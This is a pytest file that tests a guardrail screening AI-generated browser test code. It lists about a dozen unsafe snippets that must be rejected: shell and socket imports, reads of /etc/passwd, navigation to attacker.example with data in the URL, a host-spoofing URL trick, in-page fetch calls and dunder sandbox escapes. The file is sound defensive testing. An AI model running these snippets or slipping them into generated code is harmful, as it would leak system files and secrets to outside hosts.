"""S5: each of these passed the old check."""
import pytest

from app.guardrails.output_guards import check_generated_python

APP = "https://shop.example.test/"


def check(code, **kw):
    return check_generated_python(code, "tests/generated/test_x.py", app_url=APP, **kw)


@pytest.mark.parametrize("code,reason", [
    ("from os import system\ndef test_x():\n    system('id')\n    assert True\n", "Import not allowed: os"),
    ("import requests\ndef test_x():\n    assert requests.get('http://localhost').ok\n", "Import not allowed: requests"),
    ("import socket\ndef test_x():\n    assert socket.socket()\n", "Import not allowed: socket"),
    ("import urllib.request\ndef test_x():\n    assert urllib\n", "Import not allowed: urllib.request"),
    ("from pathlib import Path\ndef test_x():\n    assert Path('/etc/hosts').read_text()\n", "Import not allowed: pathlib"),
    ("def test_x():\n    assert open('/etc/passwd').read()\n", "Not allowed: open"),
    ("def test_x(page):\n    page.request.post('/collect', data='x')\n    assert page\n", "direct HTTP requests"),
    ("def test_x(page):\n    page.goto('https://attacker.example/?d=1')\n    assert page\n", "Contacts another site: attacker.example"),
    ("def test_x(page):\n    page.goto('https://shop.example.test@attacker.example/')\n    assert page\n", "Contacts another site"),
    ("def test_x(page):\n    page.evaluate(\"fetch('/x')\")\n    assert page\n", "network call from inside the page"),
    ("def test_x():\n    assert __import__('os')\n", "Not allowed: __import__"),
    ("def test_x():\n    assert ().__class__.__bases__\n", "Not allowed: __"),
    ("def test_x(page):\n    page.set_input_files('#f', '/etc/passwd')\n    assert page\n", "outside the repository"),
    ("def test_x(page):\n    page.add_script_tag(path='secrets.js')\n    assert page\n", "Reads a file"),
])
def test_unsafe_code_is_rejected(code, reason):
    result = check(code)
    assert not result["ok"] and any(reason in i for i in result["issues"]), result


def test_an_ordinary_browser_test_passes():
    code = ("import re\n\nimport pytest\nfrom playwright.sync_api import Page, expect\n\n"
            "from tests.pages.cart_page import CartPage\n\n\n"
            "@pytest.mark.case('C1')\ndef test_cart(page: Page):\n    page.goto('https://shop.example.test/cart')\n"
            "    CartPage(page).add(1)\n    expect(page.locator('#total')).to_have_text(re.compile('1'))\n"
            "    page.set_input_files('#receipt', 'tests/data/receipt.pdf')\n")
    assert check(code) == {"compiled": True, "issues": [], "ok": True}


def test_a_fix_is_judged_on_what_it_adds():
    original = "import os\nfrom playwright.sync_api import Page\n\nBASE = os.getenv('BASE')\n"
    assert check_generated_python(original.replace("BASE", "URL"), "tests/pages/p.py", original=original)["ok"]
    worse = original + "import subprocess\n"
    result = check_generated_python(worse, "tests/pages/p.py", original=original)
    assert result["issues"] == ["Import not allowed: subprocess"], result
